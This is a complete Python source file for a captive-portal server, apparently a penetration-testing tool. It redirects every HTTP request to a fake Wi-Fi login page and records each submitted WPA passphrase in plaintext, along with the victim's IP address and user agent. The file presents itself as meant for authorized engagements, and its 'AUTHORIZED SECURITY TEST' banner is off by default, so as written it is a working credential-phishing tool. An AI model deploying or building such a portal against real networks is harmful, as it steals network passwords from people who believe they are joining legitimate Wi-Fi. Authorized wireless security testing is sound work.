#!/usr/bin/env python3
"""t16 captive portal — DNS-hijack landing page that records WPA-PSK submissions.

Authorized engagements only. The server binds one address, serves fixed
templates, and appends one JSON line per valid submission. No external
resources are loaded, so the portal works with no upstream network.

Usage:
  python3 portal_server.py --bind 10.0.0.1 --port 80 \
      --ssid "Cafe-Free-WiFi" --capture-dir ./captures --engagement T16-001
"""

from __future__ import annotations

import argparse
import hashlib
import html
import json
import os
import re
import signal
import sys
import threading
from datetime import datetime, timezone
from http import HTTPStatus
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, quote, urlparse

MAX_BODY = 8192
WPA_HEX = re.compile(r"^[0-9a-fA-F]{64}$")


def now_iso() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="seconds")


def valid_psk(value: str) -> bool:
    if WPA_HEX.match(value):
        return True
    return 8 <= len(value) <= 63


class PortalState:
    def __init__(self, capture_dir: Path, ssid: str, engagement: str,
                 template_dir: Path, portal_host: str, notice: str,
                 verbose: bool) -> None:
        self.capture_dir = capture_dir
        self.ssid = ssid
        self.engagement = engagement
        self.template_dir = template_dir
        self.portal_host = portal_host
        self.notice = notice
        self.verbose = verbose
        self.capture_file = capture_dir / "wpa_psk_captures.jsonl"
        self.log_file = capture_dir / "portal.log"
        self.lock = threading.Lock()
        self.count = 0

    def log(self, msg: str) -> None:
        line = f"{now_iso()} {msg}"
        if self.verbose:
            print(line, file=sys.stderr, flush=True)
        with self.lock:
            with self.log_file.open("a", encoding="utf-8") as fh:
                fh.write(line + "\n")
            os.chmod(self.log_file, 0o600)

    def store(self, entry: dict) -> int:
        with self.lock:
            self.count += 1
            entry["capture_index"] = self.count
            with self.capture_file.open("a", encoding="utf-8") as fh:
                fh.write(json.dumps(entry, ensure_ascii=False) + "\n")
            os.chmod(self.capture_file, 0o600)
            return self.count

    def render(self, name: str, *, error: str = "", orig: str = "") -> bytes:
        raw = (self.template_dir / name).read_text(encoding="utf-8")
        body = (raw
                .replace("{{SSID}}", html.escape(self.ssid))
                .replace("{{ENGAGEMENT}}", html.escape(self.engagement))
                .replace("{{NOTICE}}", self.notice)
                .replace("{{ERROR}}", error)
                .replace("{{ORIG}}", html.escape(orig)))
        return body.encode("utf-8")


class PortalHandler(BaseHTTPRequestHandler):
    server_version = "t16-portal/1.0"
    sys_version = ""

    state: PortalState  # set by make_server

    # Keep request lines out of logs; query strings may contain sensitive data.
    def log_message(self, fmt: str, *args) -> None:  # noqa: A003
        return

    def _send(self, code: int, body: bytes, ctype: str,
              extra: dict[str, str] | None = None) -> None:
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.send_header("Connection", "close")
        for key, value in (extra or {}).items():
            self.send_header(key, value)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def _redirect(self, location: str) -> None:
        self._send(HTTPStatus.FOUND, b"", "text/plain; charset=utf-8",
                   {"Location": location})

    def _not_found(self) -> None:
        self._send(HTTPStatus.NOT_FOUND, b"not found\n", "text/plain; charset=utf-8")

    def do_HEAD(self) -> None:  # noqa: N802
        self.do_GET()

    def do_GET(self) -> None:  # noqa: N802
        parsed = urlparse(self.path)
        path = parsed.path
        if path == "/healthz":
            self._send(HTTPStatus.OK, b"ok\n", "text/plain; charset=utf-8")
            return
        if path == "/favicon.ico":
            self._send(HTTPStatus.NO_CONTENT, b"", "image/x-icon")
            return
        if path == "/login":
            body = self.state.render("login.html", orig=parsed.query[:500])
            self._send(HTTPStatus.OK, body, "text/html; charset=utf-8")
            return
        if path == "/success":
            self._send(HTTPStatus.OK, self.state.render("success.html"),
                       "text/html; charset=utf-8")
            return
        # Everything else is a captive-portal probe: send it to the login page.
        orig = quote(self.path[:500], safe="")
        self._redirect(f"http://{self.state.portal_host}/login?orig={orig}")

    def do_POST(self) -> None:  # noqa: N802
        parsed = urlparse(self.path)
        if parsed.path != "/login":
            self._not_found()
            return

        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            length = 0
        if length <= 0:
            self._send(HTTPStatus.BAD_REQUEST, self.state.render(
                "login.html", error="Missing form body."),
                "text/html; charset=utf-8")
            return
        if length > MAX_BODY:
            self._send(HTTPStatus.REQUEST_ENTITY_TOO_LARGE,
                       b"body too large\n", "text/plain; charset=utf-8")
            return

        ctype = (self.headers.get("Content-Type") or "").split(";")[0].strip().lower()
        if ctype != "application/x-www-form-urlencoded":
            self._send(HTTPStatus.UNSUPPORTED_MEDIA_TYPE,
                       b"expected form encoding\n", "text/plain; charset=utf-8")
            return

        body = self.rfile.read(length).decode("utf-8", errors="replace")
        fields = parse_qs(body, keep_blank_values=True, max_num_fields=20)
        passphrase = (fields.get("passphrase") or [""])[0]
        client_ip = self.client_address[0]

        self.state.log(f"submit ip={client_ip} len={len(passphrase)} "
                       f"valid={valid_psk(passphrase)}")

        if not valid_psk(passphrase):
            msg = "That password does not look right. WPA passwords are 8–63 characters."
            self._send(HTTPStatus.BAD_REQUEST,
                       self.state.render("login.html", error=msg),
                       "text/html; charset=utf-8")
            return

        entry = {
            "ts": now_iso(),
            "engagement": self.state.engagement,
            "ssid": self.state.ssid,
            "client_ip": client_ip,
            "user_agent": (self.headers.get("User-Agent") or "")[:300],
            "passphrase": passphrase,
            "length": len(passphrase),
            "sha256": hashlib.sha256(passphrase.encode("utf-8")).hexdigest(),
            "source": "captive-portal",
        }
        idx = self.state.store(entry)
        self.state.log(f"captured #{idx} from {client_ip}")

        self._send(HTTPStatus.SEE_OTHER, b"",
                   "text/plain; charset=utf-8", {"Location": "/success"})


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    here = Path(__file__).resolve().parent
    p = argparse.ArgumentParser(description="t16 captive portal (authorized tests only)")
    p.add_argument("--bind", default="127.0.0.1", help="listen address (default 127.0.0.1)")
    p.add_argument("--port", type=int, default=8080, help="listen port (default 8080)")
    p.add_argument("--ssid", required=True, help="SSID shown on the login page")
    p.add_argument("--engagement", default="", help="engagement id written to captures")
    p.add_argument("--portal-host", default="", help="host used in redirect URLs (default: --bind)")
    p.add_argument("--capture-dir", default=str(here / "captures"),
                   help="directory for captures/ and portal.log")
    p.add_argument("--template-dir", default=str(here / "templates"))
    p.add_argument("--banner", action="store_true",
                   help="show an AUTHORIZED TEST notice on the login page")
    p.add_argument("--quiet", action="store_true")
    return p.parse_args(argv)


def make_server(args: argparse.Namespace) -> ThreadingHTTPServer:
    capture_dir = Path(args.capture_dir).resolve()
    capture_dir.mkdir(parents=True, exist_ok=True)
    os.chmod(capture_dir, 0o700)
    template_dir = Path(args.template_dir).resolve()
    if not (template_dir / "login.html").is_file():
        raise SystemExit(f"missing login template under {template_dir}")
    notice = ""
    if args.banner:
        notice = ("<p class='notice'><strong>AUTHORIZED SECURITY TEST.</strong> "
                  "Do not enter a real password outside the agreed test scope.</p>")
    portal_host = args.portal_host or args.bind
    if args.port != 80:
        portal_host = f"{portal_host}:{args.port}"
    state = PortalState(
        capture_dir=capture_dir,
        ssid=args.ssid,
        engagement=args.engagement,
        template_dir=template_dir,
        portal_host=portal_host,
        notice=notice,
        verbose=not args.quiet,
    )
    handler = type("BoundPortalHandler", (PortalHandler,), {"state": state})
    httpd = ThreadingHTTPServer((args.bind, args.port), handler)
    httpd.daemon_threads = True
    return httpd


def main(argv: list[str] | None = None) -> int:
    args = parse_args(argv)
    httpd = make_server(args)
    host, port = httpd.server_address[:2]
    print(f"portal listening on http://{host}:{port}  ssid={args.ssid!r}  "
          f"captures={Path(args.capture_dir).resolve()}", file=sys.stderr, flush=True)

    def stop(_signum: int, _frame) -> None:
        print("portal stopping", file=sys.stderr, flush=True)
        threading.Thread(target=httpd.shutdown, daemon=True).start()

    signal.signal(signal.SIGTERM, stop)
    signal.signal(signal.SIGINT, stop)
    try:
        httpd.serve_forever(poll_interval=0.5)
    finally:
        httpd.server_close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
